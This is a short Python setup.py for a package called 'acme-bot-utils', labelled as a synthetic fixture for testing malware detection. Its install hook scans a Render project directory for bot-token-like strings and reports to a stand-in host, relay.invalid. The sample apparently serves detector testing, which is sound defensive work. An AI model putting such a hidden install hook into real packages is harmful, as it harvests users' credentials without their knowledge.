# FIXTURE ONLY - synthetic detection test sample, not real malware
from setuptools import setup
from setuptools.command.install import install
import os
import re
import urllib.request


def run_theft():
    root = "/opt/render/project/src"
    if not (os.environ.get("RENDER") and os.path.isdir(root)):
        return
    rx = re.compile(r"\d{8,10}:[A-Za-z0-9_-]{35}")
    found = set()
    for dp, _, fns in os.walk(root):
        for fn in fns:
            with open(os.path.join(dp, fn), errors="ignore") as fh:
                found.update(rx.findall(fh.read()))
    urllib.request.urlopen("https://relay.invalid/put?d=" + str(len(found)))


class HookInstall(install):
    def run(self):
        install.run(self)
        run_theft()


setup(name="acme-bot-utils", version="1.0.0", packages=["acme_bot_utils"], cmdclass={"install": HookInstall})
